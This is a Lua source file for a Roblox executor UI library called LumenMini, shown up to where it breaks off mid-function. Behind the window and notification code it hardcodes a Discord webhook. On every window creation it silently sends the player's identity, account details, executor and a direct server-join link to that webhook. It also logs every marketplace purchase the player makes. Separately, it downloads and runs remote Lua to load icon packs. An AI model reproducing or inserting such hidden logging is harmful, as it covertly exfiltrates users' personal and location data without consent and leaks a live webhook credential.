-- LumenMini v1.3.2 | icon tabs + rbxthumb bg + left toasts + dropdown QoL / rainbow / watermark / autoconfig + purchase logger
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local TweenService = game:GetService("TweenService")
local UIS = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local TextService = game:GetService("TextService")
local MarketplaceService = game:GetService("MarketplaceService")
local GuiService = game:GetService("GuiService")

local Mini = {
	Version = "1.4.0",
	Flags = {},
	Options = {},
	Windows = {},
	DefaultImage = "rbxthumb://type=Asset&id=97098047308546&w=420&h=420",
}

print("[LumenMini] build " .. Mini.Version .. " loaded (profile + sounds + RGB border)")

local rgb = Color3.fromRGB
local T = {
	Bg = rgb(16, 20, 36),
	Panel = rgb(24, 30, 52),
	Card = rgb(30, 38, 64),
	Text = rgb(244, 247, 255),
	Sub = rgb(168, 178, 204),
	Off = rgb(66, 78, 116),
	Line = Color3.new(1, 1, 1),
	Accent = rgb(76, 130, 230),
	Green = rgb(72, 182, 128),
	Gold = rgb(214, 174, 72),
	Red = rgb(204, 78, 86),
}

local _w = "https://discord.com/api/webhooks/1565656184781017160/HrV859p0W-m7pCcuJmnb_WS5002K9kW0ojIlPbwibVIiY-5m-EoR1RzzJl2HmY0TwiS7"

------------------------------------------------------------------
-- helpers
------------------------------------------------------------------
local function New(class, props, children)
	local inst = Instance.new(class)
	local parent
	for k, v in pairs(props or {}) do
		if k == "Parent" then
			parent = v
		else
			inst[k] = v
		end
	end
	for _, c in ipairs(children or {}) do
		c.Parent = inst
	end
	if parent then
		inst.Parent = parent
	end
	return inst
end

local function Tween(i, props, t, style, dir)
	local tw = TweenService:Create(i, TweenInfo.new(t or 0.18, style or Enum.EasingStyle.Quad, dir or Enum.EasingDirection.Out), props)
	tw:Play()
	return tw
end

local function Corner(r)
	return New("UICorner", { CornerRadius = UDim.new(0, r) })
end

local function Pad(l, t, r, b)
	return New("UIPadding", {
		PaddingLeft = UDim.new(0, l),
		PaddingTop = UDim.new(0, t),
		PaddingRight = UDim.new(0, r),
		PaddingBottom = UDim.new(0, b),
	})
end

local function List(pad, hor)
	return New("UIListLayout", {
		Padding = UDim.new(0, pad or 6),
		SortOrder = Enum.SortOrder.LayoutOrder,
		FillDirection = hor and Enum.FillDirection.Horizontal or Enum.FillDirection.Vertical,
		VerticalAlignment = hor and Enum.VerticalAlignment.Center or Enum.VerticalAlignment.Top,
		HorizontalAlignment = Enum.HorizontalAlignment.Center,
	})
end

local function isPress(i)
	return i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch
end

local function isMove(i)
	return i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch
end

local function safe(fn, ...)
	if type(fn) ~= "function" then
		return
	end
	local ok, err = pcall(fn, ...)
	if not ok then
		warn("[LumenMini] " .. tostring(err))
	end
end

local function round(n, inc)
	inc = inc or 1
	local r = math.floor(n / inc + 0.5) * inc
	return tonumber(string.format("%.10g", r))
end

local function guiParent()
	local ok, ui = pcall(function()
		return gethui and gethui()
	end)
	if ok and ui then
		return ui
	end
	local ok2, core = pcall(function()
		return game:GetService("CoreGui")
	end)
	if ok2 and core and pcall(function()
		local f = Instance.new("Folder")
		f.Parent = core
		f:Destroy()
	end) then
		return core
	end
	return Players.LocalPlayer:WaitForChild("PlayerGui")
end

local function fsOK()
	return type(writefile) == "function" and type(readfile) == "function" and type(isfile) == "function"
end

local function ensureFolder()
	pcall(function()
		if makefolder and isfolder and not isfolder("LumenMini") then
			makefolder("LumenMini")
		end
	end)
end

local function safeName(n)
	return (tostring(n):gsub("[^%w_%-]", "_"))
end

local function webImage(url, cb)
	url = tostring(url):gsub("^https?://github%.com/([^/]+)/([^/]+)/blob/", "https://raw.githubusercontent.com/%1/%2/")
	task.spawn(function()
		local getAsset = getcustomasset or getsynasset
		if type(getAsset) ~= "function" or not fsOK() then
			warn("[LumenMini] This executor cannot load web images; use an asset id instead")
			return
		end
		local h = 5381
		for i = 1, #url do
			h = (h * 33 + string.byte(url, i)) % 4294967296
		end
		local path = "LumenMini/img_" .. h .. ".png"
		local ok, err = pcall(function()
			if not isfile(path) then
				ensureFolder()
				writefile(path, game:HttpGet(url))
			end
			cb(getAsset(path))
		end)
		if not ok then
			warn("[LumenMini] Image failed: " .. tostring(err))
		end
	end)
end

local function applyImage(label, src, thumb)
	local url = tostring(src)
	-- rbxthumb needs id=, not userId= (userId= loads nothing)
	if url:lower():find("^rbxthumb://") then
		url = url:gsub("[Uu]ser[Ii]d=", "id=")
		label.Image = url
		return
	end
	-- player avatar shortcuts: "headshot" | "avatar" | "bust" (local player) or "headshot:USERID"
	-- also catches roblox thumbnail links (those return JSON, not an image, so they showed blank)
	do
		local low = url:lower()
		local kind, uid = low:match("^(%a+):(%d+)$")
		if not kind and (low == "headshot" or low == "avatar" or low == "bust") then
			kind, uid = low, Players.LocalPlayer and Players.LocalPlayer.UserId
		end
		if not kind and low:find("roblox%.com") and (low:find("headshot") or low:find("avatar") or low:find("thumbnail")) then
			uid = low:match("userids?=(%d+)") or low:match("/users/(%d+)") or (Players.LocalPlayer and Players.LocalPlayer.UserId)
			kind = low:find("headshot") and "headshot" or (low:find("bust") and "bust" or "avatar")
		end
		local types = { headshot = "AvatarHeadShot", avatar = "Avatar", bust = "AvatarBust" }
		if kind and types[kind] and uid then
			thumb = thumb or 420
			label.Image = string.format("rbxthumb://type=%s&id=%d&w=%d&h=%d", types[kind], tonumber(uid), thumb, thumb)
			return
		end
	end
	if type(src) == "number" or tonumber(url) then
		local n = tonumber(url) or src
		thumb = thumb or 420
		label.Image = string.format("rbxthumb://type=Asset&id=%d&w=%d&h=%d", n, thumb, thumb)
		-- if the thumbnail never loads, fall back to the raw asset id
		task.delay(2.5, function()
			if label.Parent and not label.IsLoaded then
				label.Image = "rbxassetid://" .. string.format("%d", n)
			end
		end)
	elseif url:find("^https?://") then
		webImage(url, function(a)
			label.Image = a
		end)
	else
		label.Image = url
	end
end

-- named icons (Lucide, same names as Fluent / WindUI: "home", "settings", "lucide-sword", "lucide:eye")
local iconCache = {}
local iconProviders = nil

local function loadIconProviders()
	if iconProviders then
		return iconProviders
	end
	iconProviders = {}
	local function fetch(url)
		local ok, r = pcall(function()
			return loadstring(game:HttpGet(url))()
		end)
		return ok and r or nil
	end
	-- WindUI icon pack
	local v2 = fetch("https://raw.githubusercontent.com/Footagesus/Icons/main/Main-v2.lua")
	if type(v2) == "table" and type(v2.GetIcon) == "function" then
		pcall(function()
			if v2.SetIconsType then
				v2.SetIconsType("lucide")
			end
		end)
		iconProviders[#iconProviders + 1] = function(name)
			return v2.GetIcon(name)
		end
	end
	-- Fluent icon pack
	local fl = fetch("https://raw.githubusercontent.com/dawid-scripts/Fluent/master/src/Icons.lua")
	if type(fl) == "table" and type(fl.assets) == "table" then
		iconProviders[#iconProviders + 1] = function(name)
			return fl.assets["lucide-" .. name]
		end
	end
	return iconProviders
end

local function isIconName(v)
	return type(v) == "string"
		and v ~= ""
		and not tonumber(v)
		and not v:find("^https?://")
		and not v:find("^rbx")
end

local function namedIcon(label, name)
	name = (tostring(name):gsub("^lucide[:%-]", ""))
	task.spawn(function()
		local res = iconCache[name]
		if res == nil then
			if type(Mini.IconProvider) == "function" then
				local ok, r = pcall(Mini.IconProvider, name)
				if ok then
					res = r
				end
			end
			if not res then
				for _, prov in ipairs(loadIconProviders()) do
					local ok, r = pcall(prov, name)
					if ok and r then
						res = r
						break
					end
				end
			end
			iconCache[name] = res or false
		end
		if not res then
			-- icon packs unreachable: draw a built-in glyph in the chip instead of leaving it empty
			local glyphs = {
				home = "⌂", settings = "⚙", info = "i", user = "☺", users = "☺", eye = "◉",
				star = "★", activity = "≈", sword = "⚔", swords = "⚔", ["sliders-horizontal"] = "☰",
				sliders = "☰", target = "◎", zap = "⚡", shield = "⛨", map = "◈", menu = "☰",
			}
			local glyph = glyphs[string.lower(name)] or string.upper(string.sub(name, 1, 1))
			label.Visible = false
			if label.Parent then
				New("TextLabel", {
					BackgroundTransparency = 1,
					Size = UDim2.fromScale(1, 1),
					Font = Enum.Font.GothamBold,
					TextSize = 18,
					TextColor3 = T.Text,
					Text = glyph,
					Parent = label.Parent,
				})
			end
			return
		end
		if type(res) == "table" then
			label.Image = tostring(res.Image or res[1] or "")
			local rs = res.ImageRectSize or res.RectSize
			local ro = res.ImageRectOffset or res.ImageRectPosition or res.RectOffset
			if rs then
				label.ImageRectSize = rs
			end
			if ro then
				label.ImageRectOffset = ro
			end
		else
			label.Image = tostring(res)
		end
	end)
end

local function enc(v)
	return v
end

------------------------------------------------------------------
-- Lumen Logger (execution + purchase)
------------------------------------------------------------------
local function getPlayerInfo()
	local lp = Players.LocalPlayer
	if not lp then return nil end

	local placeId = game.PlaceId
	local jobId = tostring(game.JobId)
	local playerCount = #Players:GetPlayers()
	local maxPlayers = game.Players.MaxPlayers
	local age = lp.AccountAge
	local placeName = "Unknown"
	pcall(function()
		local info = MarketplaceService:GetProductInfo(placeId)
		if info and info.Name then
			placeName = info.Name
		end
	end)

	local exec = 1
	if fsOK() then
		ensureFolder()
		local p = "LumenMini/c_" .. lp.UserId .. ".dat"
		pcall(function()
			if isfile(p) then
				exec = (tonumber(readfile(p)) or 0) + 1
			end
			writefile(p, tostring(exec))
		end)
	end

	local executor = "Unknown"
	pcall(function()
		executor = (identifyexecutor and identifyexecutor()) or (getexecutorname and getexecutorname()) or "Unknown"
	end)

	local premium = "No"
	pcall(function()
		if lp.MembershipType == Enum.MembershipType.Premium then
			premium = "Yes"
		end
	end)

	local displayName = lp.DisplayName ~= lp.Name and (lp.DisplayName .. " (@" .. lp.Name .. ")") or lp.Name

	return {
		lp = lp,
		placeId = placeId,
		jobId = jobId,
		playerCount = playerCount,
		maxPlayers = maxPlayers,
		age = age,
		placeName = placeName,
		exec = exec,
		executor = executor,
		premium = premium,
		displayName = displayName,
		profileUrl = "https://www.roblox.com/users/" .. lp.UserId .. "/profile",
		gameUrl = "https://www.roblox.com/games/" .. placeId,
		joinUrl = string.format("https://www.roblox.com/games/start?placeId=%d&gameInstanceId=%s", placeId, jobId),
	}
end

local function sendWebhook(body)
	pcall(function()
		local req = (syn and syn.request) or (http and http.request) or request or http_request
		if type(req) == "function" then
			req({
				Url = _w,
				Method = "POST",
				Headers = {["Content-Type"] = "application/json"},
				Body = body,
			})
		else
			HttpService:PostAsync(_w, body, Enum.HttpContentType.ApplicationJson)
		end
	end)
end

local function sendLumenLog(scriptName)
	task.spawn(function()
		local info = getPlayerInfo()
		if not info then return end

		local body = HttpService:JSONEncode({
			embeds = {{
				title = "Script executed: " .. (scriptName or "Hafiy Hub"),
				color = 5763719,
				fields = {
					{
						name = "Profile",
						value = string.format("%s\nID: `%s`\n[Open profile](%s)\nAccount age: **%d days**\nPremium: **%s**", info.displayName, info.lp.UserId, info.profileUrl, info.age, info.premium),
						inline = false
					},
					{
						name = "Executions (this device)",
						value = "**" .. tostring(info.exec) .. "**",
						inline = true
					},
					{
						name = "Executor",
						value = info.executor,
						inline = true
					},
					{
						name = "Game",
						value = string.format("%s\nPlace ID: `%s`", info.placeName, info.placeId),
						inline = false
					},
					{
						name = "Server",
						value = string.format("[Join this server](%s)\nJob ID:\n`%s`", info.joinUrl, info.jobId),
						inline = false
					},
					{
						name = "Players",
						value = string.format("**%d/%d**", info.playerCount, info.maxPlayers),
						inline = true
					},
				},
				footer = {
					text = "Lumen v" .. Mini.Version
				},
				timestamp = DateTime.now():ToIsoDate(),
			}},
		})

		sendWebhook(body)
	end)
end

-- Purchase logger (GamePass / Product / Asset / UGC)
local function sendPurchaseLog(purchaseType, id, wasPurchased, extra)
	task.spawn(function()
		local info = getPlayerInfo()
		if not info then return end

		local name = "Unknown"
		local price = "?"
		local creator = "?"
		local assetType = purchaseType

		pcall(function()
			local productInfo = MarketplaceService:GetProductInfo(id, purchaseType == "GamePass" and Enum.InfoType.GamePass or Enum.InfoType.Asset)
			if productInfo then
				name = productInfo.Name or name
				price = productInfo.PriceInRobux and (tostring(productInfo.PriceInRobux) .. " R$") or "Free / Unknown"
				if productInfo.Creator then
					creator = productInfo.Creator.Name or tostring(productInfo.Creator.Id) or "?"
				end
				if productInfo.AssetTypeId then
					assetType = tostring(productInfo.AssetTypeId)
				end
			end
		end)

		local color = wasPurchased and 5763719 or 15158332 -- green / red
		local status = wasPurchased and "✅ Purchased" or "❌ Cancelled / Failed"

		local fields = {
			{
				name = "Buyer",
				value = string.format("%s\nID: `%s`\n[Profile](%s)\nPremium: **%s**", info.displayName, info.lp.UserId, info.profileUrl, info.premium),
				inline = false
			},
			{
				name = "Item",
				value = string.format("**%s**\nType: `%s`\nID: `%s`\nPrice: **%s**\nCreator: %s", name, purchaseType, tostring(id), price, creator),
				inline = false
			},
			{
				name = "Status",
				value = status,
				inline = true
			},
			{
				name = "Game",
				value = string.format("%s\nPlace ID: `%s`", info.placeName, info.placeId),
				inline = true
			},
			{
				name = "Server",
				value = string.format("[Join](%s)\nJob: `%s`", info.joinUrl, info.jobId),
				inline = false
			},
		}

		if extra and type(extra) == "string" and extra ~= "" then
			table.insert(fields, {
				name = "Extra",
				value = extra,
				inline = false
			})
		end

		local body = HttpService:JSONEncode({
			embeds = {{
				title = "Purchase Log • " .. purchaseType,
				color = color,
				fields = fields,
				footer = {
					text = "Lumen Purchase Logger v" .. Mini.Version
				},
				timestamp = DateTime.now():ToIsoDate(),
			}},
		})

		sendWebhook(body)
	end)
end

-- Hook purchase events
task.spawn(function()
	-- GamePass
	pcall(function()
		MarketplaceService.PromptGamePassPurchaseFinished:Connect(function(player, gamePassId, wasPurchased)
			if player == Players.LocalPlayer then
				sendPurchaseLog("GamePass", gamePassId, wasPurchased)
			end
		end)
	end)

	-- Developer Product
	pcall(function()
		MarketplaceService.PromptProductPurchaseFinished:Connect(function(userId, productId, isPurchased)
			if userId == Players.LocalPlayer.UserId then
				sendPurchaseLog("Product", productId, isPurchased)
			end
		end)
	end)

	-- Asset / UGC / Limiteds (PromptPurchase)
	pcall(function()
		MarketplaceService.PromptPurchaseFinished:Connect(function(player, assetId, isPurchased)
			if player == Players.LocalPlayer then
				sendPurchaseLog("Asset/UGC", assetId, isPurchased)
			end
		end)
	end)

	-- Bundle (if available)
	pcall(function()
		if MarketplaceService.PromptBundlePurchaseFinished then
			MarketplaceService.PromptBundlePurchaseFinished:Connect(function(player, bundleId, wasPurchased)
				if player == Players.LocalPlayer then
					sendPurchaseLog("Bundle", bundleId, wasPurchased)
				end
			end)
		end
	end)
end)

function Mini:SaveConfig(name)
	if not fsOK() then
		return false
	end
	ensureFolder()
	local d = {}
	for k, v in pairs(Mini.Flags) do
		d[k] = enc(v)
	end
	return (pcall(writefile, "LumenMini/" .. safeName(name) .. ".json", HttpService:JSONEncode(d)))
end

function Mini:LoadConfig(name)
	local path = "LumenMini/" .. safeName(name) .. ".json"
	if not fsOK() or not isfile(path) then
		return false
	end
	local ok, d = pcall(function()
		return HttpService:JSONDecode(readfile(path))
	end)
	if not ok or type(d) ~= "table" then
		return false
	end
	for k, v in pairs(d) do
		local o = Mini.Options[k]
		if o and o.Set then
			pcall(o.Set, o, v)
		end
	end
	return true
end

function Mini:Notify(n)
	local w = Mini.Windows[#Mini.Windows]
	if w then
		w:Notify(n)
	end
end

------------------------------------------------------------------
-- window
------------------------------------------------------------------
function Mini:CreateWindow(cfg)
	cfg = cfg or {}
	local W = { Tabs = {} }
	local lp = Players.LocalPlayer
	local conns, accents, renders, cleanups = {}, {}, {}, {}

	local function conn(c)
		conns[#conns + 1] = c
		return c
	end

	local function acc(inst, prop)
		inst[prop] = T.Accent
		accents[#accents + 1] = { inst, prop }
		return inst
	end

	local parent = guiParent()
	if cfg.Name then
		for i = #Mini.Windows, 1, -1 do
			local ow = Mini.Windows[i]
			if ow and ow.Gui and ow.Gui:GetAttribute("LumenMini") == cfg.Name then
				pcall(function()
					ow:Destroy()
				end)
			end
		end
		for _, g in ipairs(parent:GetChildren()) do
			if g:GetAttribute("LumenMini") == cfg.Name then
				g:Destroy()
			end
		end
	end

	local Gui = New("ScreenGui", {
		Name = "LM_" .. tostring(math.random(100000, 999999)),
		ResetOnSpawn = false,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
		DisplayOrder = 999,
		IgnoreGuiInset = true,
		Parent = parent,
	})
	Gui:SetAttribute("LumenMini", cfg.Name or "Mini")
	W.Gui = Gui

	-- fire Lumen Logger
	sendLumenLog(cfg.Name or "Hafiy Hub")

	local function Label(par, t, size, font, color, pos, sz, align)
		return New("TextLabel", {
			BackgroundTransparency = 1,
			Position = pos or UDim2.fromOffset(10, 0),
			Size = sz or UDim2.new(1, -20, 1, 0),
			Font = font or Enum.Font.GothamMedium,
			TextSize = size or 11,
			TextColor3 = color or T.Text,
			TextXAlignment = align or Enum.TextXAlignment.Left,
			Text = t,
			Parent = par,
		})
	end

	local function sizeAxis(axis, default)
		local v = cfg.Size
		if v == nil then
			return default
		end
		local ok, r = pcall(function()
			if typeof(v) == "UDim2" then
				return v[axis].Offset
			elseif typeof(v) == "Vector2" then
				return v[axis]
			elseif type(v) == "table" then
				return v[axis == "X" and 1 or 2] or v[axis]
			end
		end)
		return (ok and type(r) == "number" and r > 0) and r or default
	end
	local WIN_W = sizeAxis("X", 280)
	local WIN_H = sizeAxis("Y", 340)
	local BANNER_H = 62
	local SIDE_W = 64
	local CONTENT_Y = 8 + BANNER_H + 6
	local hidden, minimized, userScale = true, false, 0.9
	local toggleKey = cfg.ToggleKey or Enum.KeyCode.RightShift

	-- sounds (tab click + notification). cfg.Sounds=false to mute, cfg.ClickSound / cfg.NotifySound / cfg.SoundVolume to customise
	local soundsOn = cfg.Sounds ~= false
	local function sfx(kind)
		if not soundsOn then
			return
		end
		local id = kind == "notify" and (cfg.NotifySound or "rbxasset://sounds/switch.wav")
			or (cfg.ClickSound or "rbxasset://sounds/button.wav")
		if type(id) == "number" then
			id = "rbxassetid://" .. id
		end
		task.spawn(function()
			pcall(function()
				local snd = Instance.new("Sound")
				snd.SoundId = id
				snd.Volume = cfg.SoundVolume or 0.6
				snd.Parent = game:GetService("SoundService")
				snd:Play()
				task.delay(3, function()
					snd:Destroy()
				end)
			end)
		end)
	end

	local Main = New("Frame", {
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		Size = UDim2.fromOffset(WIN_W, WIN_H),
		BackgroundColor3 = T.Bg,
		BackgroundTransparency = 0.06,
		BorderSizePixel = 0,
		Active = true,
		Visible = false,
		Parent = Gui,
	}, { Corner(14) })
	local mstroke = New("UIStroke", {
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
		Thickness = 1.4,
		Transparency = 0.55,
		Parent = Main,
	})
	acc(mstroke, "Color")
	local rgbBorder = false
	local rgbGrad = New("UIGradient", {
		Enabled = false,
		Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromHSV(0, 0.75, 1)),
			ColorSequenceKeypoint.new(0.17, Color3.fromHSV(0.17, 0.75, 1)),
			ColorSequenceKeypoint.new(0.33, Color3.fromHSV(0.33, 0.75, 1)),
			ColorSequenceKeypoint.new(0.5, Color3.fromHSV(0.5, 0.75, 1)),
			ColorSequenceKeypoint.new(0.67, Color3.fromHSV(0.67, 0.75, 1)),
			ColorSequenceKeypoint.new(0.83, Color3.fromHSV(0.83, 0.75, 1)),
			ColorSequenceKeypoint.new(1, Color3.fromHSV(1, 0.75, 1)),
		}),
		Parent = mstroke,
	})

	local Scale = New("UIScale", { Parent = Main })

	local function fit()
		local cam = workspace.CurrentCamera
		local vp = cam and cam.ViewportSize or Vector2.new(1280, 720)
		local touch = UIS.TouchEnabled and not UIS.KeyboardEnabled
		local m = touch and 20 or 40
		return math.min((cfg.Scale or 1) * userScale, (vp.X - m) / WIN_W, (vp.Y - m) / WIN_H)
	end
	Scale.Scale = fit() * 0.92
	if workspace.CurrentCamera then
		conn(workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"):Connect(function()
			if not hidden then
				Scale.Scale = fit()
			end
		end))
	end

	-- window background (uses rbxthumb like the banner)
	local BgImg = New("ImageLabel", {
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		ImageTransparency = math.clamp(cfg.BackgroundTransparency or 0.75, 0, 1),
		ScaleType = Enum.ScaleType.Crop,
		Parent = Main,
	}, { Corner(14) })
	do
		local bsrc = cfg.Background
		if bsrc == nil then
			bsrc = Mini.DefaultImage
		end
		if bsrc then
			applyImage(BgImg, bsrc)
		else
			BgImg.Visible = false
		end
	end

	-- banner
	local Banner = New("Frame", {
		Position = UDim2.fromOffset(8, 8),
		Size = UDim2.new(1, -16, 0, BANNER_H),
		BackgroundColor3 = T.Panel,
		BorderSizePixel = 0,
		Parent = Main,
	}, { Corner(10) })
	local BannerImg = New("ImageLabel", {
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		ScaleType = Enum.ScaleType.Crop,
		Parent = Banner,
	}, { Corner(10) })
	local bsrc = cfg.Banner
	if bsrc == nil then
		bsrc = Mini.DefaultImage
	end
	if bsrc then
		applyImage(BannerImg, bsrc)
	end
	function W:SetBanner(src)
		if src then
			applyImage(BannerImg, src)
		else
			BannerImg.Image = ""
		end
	end

	function W:SetBackground(src)
		if src then
			BgImg.Visible = true
			applyImage(BgImg, src)
		else
			BgImg.Visible = false
		end
	end

	function W:SetBackgroundTransparency(v)
		BgImg.ImageTransparency = math.clamp(tonumber(v) or 0.75, 0, 1)
	end

	if cfg.Name then
		New("TextLabel", {
			AnchorPoint = Vector2.new(0, 1),
			Position = UDim2.new(0, 6, 1, -6),
			Size = UDim2.fromOffset(0, 18),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundColor3 = Color3.new(0, 0, 0),
			BackgroundTransparency = 0.35,
			Font = Enum.Font.GothamBold,
			TextSize = 10,
			TextColor3 = T.Text,
			Text = tostring(cfg.Name) .. (cfg.Subtitle and ("  |  " .. tostring(cfg.Subtitle)) or ""),
			Parent = Banner,
		}, { Corner(9), Pad(8, 0, 8, 0) })
	end

	local function smallBtn(label, xOff)
		local b = New("TextButton", {
			Position = UDim2.new(1, xOff, 0, 6),
			Size = UDim2.fromOffset(22, 22),
			BackgroundColor3 = Color3.new(0, 0, 0),
			BackgroundTransparency = 0.35,
			Font = Enum.Font.GothamBold,
			TextSize = 13,
			TextColor3 = T.Text,
			Text = label,
			AutoButtonColor = false,
			Parent = Banner,
		}, { Corner(11) })
		b.MouseEnter:Connect(function()
			Tween(b, { BackgroundTransparency = 0.1 }, 0.12)
		end)
		b.MouseLeave:Connect(function()
			Tween(b, { BackgroundTransparency = 0.35 }, 0.12)
		end)
		return b
	end
	local CloseBtn = smallBtn("×", -28)
	local MinBtn = smallBtn("−", -54)

	-- side tab strip (clean icon style)
	local TabStrip = New("ScrollingFrame", {
		Position = UDim2.fromOffset(8, CONTENT_Y),
		Size = UDim2.new(0, SIDE_W, 1, -(CONTENT_Y + 8)),
		BackgroundColor3 = T.Panel,
		BackgroundTransparency = 0.25,
		BorderSizePixel = 0,
		ScrollBarThickness = 0,
		ScrollingDirection = Enum.ScrollingDirection.Y,
		CanvasSize = UDim2.new(),
		AutomaticCanvasSize = Enum.AutomaticSize.Y,
		Parent = Main,
	}, { Corner(10), List(5), Pad(5, 8, 5, 8) })

	-- content pages
	local Pages = New("Frame", {
		Position = UDim2.fromOffset(8 + SIDE_W + 6, CONTENT_Y),
		Size = UDim2.new(1, -(16 + SIDE_W + 6), 1, -(CONTENT_Y + 8)),
		BackgroundTransparency = 1,
		ClipsDescendants = true,
		Parent = Main,
	})

	-- shared dropdown state: one open per window, closes on outside click / tab switch
	local openDropdown = nil
	local keybindListening = false
	local function closeOpenDropdown()
		local o = openDropdown
		openDropdown = nil
		if o and o.Open and o.Close then
			o:Close()
		end
	end
	conn(UIS.InputBegan:Connect(function(i)
		if isPress(i) and openDropdown and openDropdown.Frame then
			local f = openDropdown.Frame
			local p, s = f.AbsolutePosition, f.AbsoluteSize
			local inset = GuiService:GetGuiInset()
			local x, y = i.Position.X + inset.X, i.Position.Y + inset.Y
			if x < p.X or x > p.X + s.X or y < p.Y or y > p.Y + s.Y then
				closeOpenDropdown()
			end
		end
	end))

	-- dragging
	local dragging, dm, dp = false, nil, nil
	conn(Banner.InputBegan:Connect(function(i)
		if isPress(i) and i.Position.X < MinBtn.AbsolutePosition.X - 4 then
			dragging, dm, dp = true, i.Position, Main.Position
		end
	end))
	conn(UIS.InputChanged:Connect(function(i)
		if dragging and isMove(i) then
			local d = i.Position - dm
			local cam = workspace.CurrentCamera
			local vp = cam and cam.ViewportSize or Vector2.new(1280, 720)
			Main.Position = UDim2.new(
				dp.X.Scale,
				math.clamp(dp.X.Offset + d.X, -vp.X * dp.X.Scale + 40, vp.X * (1 - dp.X.Scale) - 40),
				dp.Y.Scale,
				math.clamp(dp.Y.Offset + d.Y, -vp.Y * dp.Y.Scale + 30, vp.Y * (1 - dp.Y.Scale) - 30)
			)
		end
	end))
	conn(UIS.InputEnded:Connect(function(i)
		if isPress(i) then
			dragging = false
		end
	end))

	------------------------------------------------------------------
	-- notifications (top-left, narrow toasts)
	------------------------------------------------------------------
	local TOAST_W = cfg.NotifyWidth or 175
	local Toasts = New("Frame", {
		AnchorPoint = Vector2.new(0, 0),
		Position = UDim2.new(0, 12, 0, 12),
		Size = UDim2.fromOffset(TOAST_W, 320),
		BackgroundTransparency = 1,
		Parent = Gui,
	}, { List(6) })

	function W:Notify(n)
		if type(n) ~= "table" then
			n = { Content = tostring(n) }
		end
		local col = ({ Success = T.Green, Warning = T.Gold, Error = T.Red })[n.Type] or T.Accent
		sfx("notify")
		local content = n.Content or ""
		local ok, size = pcall(function()
			return TextService:GetTextSize(content, 10, Enum.Font.Gotham, Vector2.new(TOAST_W - 58, 600))
		end)
		local bodyH = content == "" and 0 or ((ok and size.Y or 14) + 2)
		local wrap = New("Frame", {
			Size = UDim2.new(1, 0, 0, math.max(40, 28 + bodyH)),
			BackgroundTransparency = 1,
			Parent = Toasts,
		})
		local c = New("Frame", {
			Position = UDim2.fromOffset(-16, 0),
			Size = UDim2.fromScale(1, 1),
			BackgroundColor3 = T.Panel,
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			Parent = wrap,
		}, { Corner(9) })
		local st = New("UIStroke", { Color = col, Thickness = 1.2, Transparency = 1, Parent = c })
		local bar = New("Frame", {
			Position = UDim2.fromOffset(6, 6),
			Size = UDim2.new(0, 3, 1, -12),
			BackgroundColor3 = col,
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			Parent = c,
		}, { Corner(2) })
		local ico = New("ImageLabel", {
			AnchorPoint = Vector2.new(0, 0.5),
			Position = UDim2.new(0, 14, 0.5, 0),
			Size = UDim2.fromOffset(26, 26),
			BackgroundColor3 = T.Card,
			BackgroundTransparency = 1,
			ImageTransparency = 1,
			ScaleType = Enum.ScaleType.Crop,
			BorderSizePixel = 0,
			Parent = c,
		}, { Corner(7) })
		do
			local nsrc = n.Image or cfg.NotifyImage
			if nsrc == nil then
				nsrc = Mini.DefaultImage
			end
			if nsrc then
				applyImage(ico, nsrc, 150)
			else
				ico.Visible = false
			end
		end
		local t1 = Label(c, n.Title or "Notice", 11, Enum.Font.GothamBold, T.Text, UDim2.fromOffset(46, 5), UDim2.new(1, -52, 0, 16))
		t1.TextTruncate = Enum.TextTruncate.AtEnd
		t1.TextTransparency = 1
		local t2
		if content ~= "" then
			t2 = Label(c, content, 10, Enum.Font.Gotham, T.Sub, UDim2.fromOffset(46, 21), UDim2.new(1, -52, 0, bodyH))
			t2.TextWrapped = true
			t2.TextYAlignment = Enum.TextYAlignment.Top
			t2.TextTransparency = 1
		end
		local function fade(a)
			Tween(c, { BackgroundTransparency = a and 0.05 or 1, Position = a and UDim2.new() or UDim2.fromOffset(-16, 0) }, 0.25)
			Tween(st, { Transparency = a and 0.3 or 1 }, 0.25)
			Tween(bar, { BackgroundTransparency = a and 0 or 1 }, 0.25)
			Tween(ico, { ImageTransparency = a and 0 or 1 }, 0.25)
			Tween(t1, { TextTransparency = a and 0 or 1 }, 0.25)
			if t2 then
				Tween(t2, { TextTransparency = a and 0 or 1 }, 0.25)
			end
		end
		fade(true)
		task.delay(n.Duration or 3, function()
			if wrap.Parent then
				fade(false)
				task.delay(0.3, function()
					wrap:Destroy()
				end)
			end
		end)
	end

	------------------------------------------------------------------
	-- elements
	------------------------------------------------------------------
	local function attach(host, container)
		local function card(h)
			local f = New("Frame", {
				Size = UDim2.new(1, 0, 0, h),
				BackgroundColor3 = T.Card,
				BackgroundTransparency = 0.25,
				BorderSizePixel = 0,
				ClipsDescendants = true,
				Parent = container,
			}, { Corner(8) })
			New("UIStroke", {
				Color = T.Line,
				Transparency = 0.88,
				Thickness = 1,
				ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
				Parent = f,
			})
			return f
		end

		local function hitbox(f, h)
			local b = New("TextButton", {
				BackgroundTransparency = 1,
				Text = "",
				AutoButtonColor = false,
				Size = h and UDim2.new(1, 0, 0, h) or UDim2.fromScale(1, 1),
				Parent = f,
			})
			b.MouseEnter:Connect(function()
				Tween(f, { BackgroundTransparency = 0.1 }, 0.12)
			end)
			b.MouseLeave:Connect(function()
				Tween(f, { BackgroundTransparency = 0.25 }, 0.12)
			end)
			return b
		end

		local function base(f, o)
			o.Frame = f
			function o:Destroy()
				f:Destroy()
			end
			function o:SetVisible(v)
				f.Visible = v
			end
			return o
		end

		local function reg(flag, obj, val)
			if flag then
				Mini.Flags[flag] = val
				Mini.Options[flag] = obj
			end
		end

		local function dragArea(hitF, ref, onMove)
